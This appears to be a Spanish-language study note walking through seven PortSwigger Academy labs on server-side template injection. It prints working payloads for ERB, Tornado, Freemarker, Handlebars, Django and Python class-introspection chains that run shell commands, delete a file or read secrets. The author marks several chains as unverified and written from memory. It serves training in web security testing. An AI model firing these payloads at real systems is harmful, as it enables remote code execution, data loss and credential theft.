---
tipo: fuente
autor: "PortSwigger"
url: "https://portswigger.net/web-security/server-side-template-injection"
formato: curso
leido: 
aliases:
  - PortSwigger SSTI
tags:
  - dominio/web
---

# @portswigger-ssti-labs

## De qué va

Academy de PortSwigger, módulo **Server-side template injection**. Siete labs: contexto de texto y de código, identificación por documentación, divulgación de info, sandbox y exploit a medida. Ejes en [[MOC - SSTI]].

## Progresión del módulo

ERB básico (texto) → contexto de código (Tornado) → motor desconocido vía documentación (Freemarker) → lenguaje desconocido con exploit documentado → info disclosure por objetos del usuario (Django) → entorno sandbox (escape) → exploit custom (introspección).

## Labs

### Basic server-side template injection

> [!example]- Solución
> **Aísla:** contexto de texto, ERB → [[SSTI - de detección a RCE]]
>
> 1. Un producto "out of stock" muestra un mensaje que parece renderizado por template. La URL lleva el nombre: `GET /?message=...`.
> 2. Fingerprint/confirmación matemática: `<%= 7*7 %>` → si imprime `49`, es ERB (Ruby).
> 3. ERB permite ejecutar comandos del sistema.
> 4. **Payload:** `<%= system('rm /home/carlos/morale.txt') %>`.
> 5. **Confirma:** el archivo objetivo se borra (lab resuelto).

^basico-erb

### Basic server-side template injection, code context

> [!example]- Solución
> **Aísla:** contexto de código, Tornado (Python) → [[SSTI - de detección a RCE]]
>
> 1. El input (`blog-post-author-display`) se inserta **dentro** de una expresión del template (`user.name`), no en texto libre. Hay que cerrar esa expresión y abrir la mía.
> 2. Confirmo: `user.name}}{{7*7}}` → imprime `49` ⇒ Tornado.
> 3. **Payload:** `user.name}}{%import os%}{{os.system('rm /home/carlos/morale.txt')`.
> 4. **Confirma:** archivo borrado.

^code-context-tornado

### Server-side template injection using documentation

> [!example]- Solución
> **Aísla:** motor identificado por docs → [[SSTI - identificación del motor]]
>
> 1. Hay un campo editable que se renderiza. No sé el motor: meto `${{<%[%'"}}%\` para **provocar un error** que delate el stack → Freemarker (Java).
> 2. Leo la documentación de Freemarker para la vía de ejecución (`Execute`).
> 3. **Payload:** `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("rm /home/carlos/morale.txt")}`.
> 4. **Confirma:** archivo borrado.

^documentacion-freemarker

### Server-side template injection in an unknown language with a documented exploit

> [!warning] Pasos de memoria — verificar contra el lab
> **Aísla:** [[SSTI - identificación del motor]]
>
> 1. Motor y lenguaje desconocidos. Fingerprint con payloads poliglotas y errores → identifico el motor (Handlebars / Node en este lab).
> 2. Busco el **exploit público** documentado del motor (cadena que llega a `require('child_process')`).
> 3. **Payload:** el PoC de Handlebars que ejecuta `require('child_process').exec('rm /home/carlos/morale.txt')`.
> 4. **Confirma:** archivo borrado. Verificar la cadena exacta contra el lab vivo.

^unknown-handlebars

### Server-side template injection with information disclosure via user-supplied objects

> [!example]- Solución
> **Aísla:** info disclosure, Django → [[SSTI - identificación del motor]]
>
> 1. Motor Django; el template no da RCE directo pero expone objetos. Objetivo: leer la `SECRET_KEY`.
> 2. Enumero objetos disponibles con `{% debug %}` para ver qué hay en el contexto.
> 3. **Payload:** `{{settings.SECRET_KEY}}`.
> 4. **Confirma:** la clave secreta aparece en la respuesta (se envía como solución del lab).

^info-django

### Server-side template injection in a sandboxed environment

> [!warning] Pasos de memoria — verificar contra el lab (expert)
> **Aísla:** escape de sandbox, Freemarker → [[SSTI - de detección a RCE]]
>
> 1. Freemarker con sandbox que bloquea `Execute` y las utilidades peligrosas.
> 2. Escapo vía introspección de clase desde un objeto permitido: `product.getClass().getProtectionDomain().getCodeSource()...` para alcanzar un cargador/lectura y leer el archivo objetivo.
> 3. **Objetivo típico:** leer `/home/carlos/my_password.txt` y enviarlo.
> 4. **Confirma:** contenido del archivo obtenido. Verificar la cadena de introspección contra el lab vivo.

^sandbox-freemarker

### Server-side template injection with a custom exploit

> [!warning] Pasos de memoria — verificar contra el lab (expert)
> **Aísla:** exploit a medida (introspección) → [[SSTI - de detección a RCE]]
>
> 1. Sin exploit público: construyo la cadena desde un objeto base del template.
> 2. En Python subo por la jerarquía: `__class__` → `__mro__` → `__subclasses__()` hasta encontrar `subprocess.Popen` (o `os`), y lo invoco.
> 3. **Payload:** la cadena `<objeto>.__class__.__mro__[1].__subclasses__()[<idx Popen>]('rm /home/carlos/morale.txt', shell=True)` adaptada al índice real.
> 4. **Confirma:** archivo borrado. El índice de `__subclasses__` cambia por entorno: verificar contra el lab vivo.

^custom-introspeccion

## Qué me llevo

- [ ] Validar → [[SSTI - de detección a RCE]] · [[SSTI - identificación del motor]] (`probado:` → fecha, `contexto: portswigger-academy`)
- [ ] Payloads por motor (ERB, Tornado, Freemarker, Jinja, Django, Handlebars) → [[SSTI - payloads por motor - matriz de referencia]]

## Notas

Los tres últimos (unknown language, sandbox, custom) quedan marcados para verificar: la cadena exacta depende del motor y del objeto base. [[SSTI - lectura sin ejecución]] (no emite telemetría) está documentado en el MOC.
